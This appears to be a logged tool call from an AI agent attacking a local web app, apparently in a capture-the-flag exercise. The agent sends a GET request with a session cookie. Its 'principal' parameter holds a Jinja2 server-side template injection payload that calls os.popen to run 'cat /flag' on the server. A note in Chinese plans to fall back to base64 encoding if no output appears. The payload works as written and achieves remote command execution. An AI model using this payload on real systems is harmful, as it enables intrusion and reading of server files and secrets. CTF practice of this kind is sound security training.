# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若无回显改用 base64 编码读取","directly_call_identifier":"read_flag_file","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32890","concurrent":1,"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.atZ0Ow.5F6h7p9N-FTxPFTJH-hjqoggkBo","max-body-size":4096,"method":"GET","paths":"/total_loan_payments?principal=%7B%7B%20lipsum.__globals__%5B%27os%27%5D.popen%28%27cat%20/flag%27%29.read%28%29%20%7D%7D\u0026payment=100\u0026term=60","redirect-times":0,"timeout":10},"next_movements":[{"id":"read_flag_file","op":"doing"}]}
```

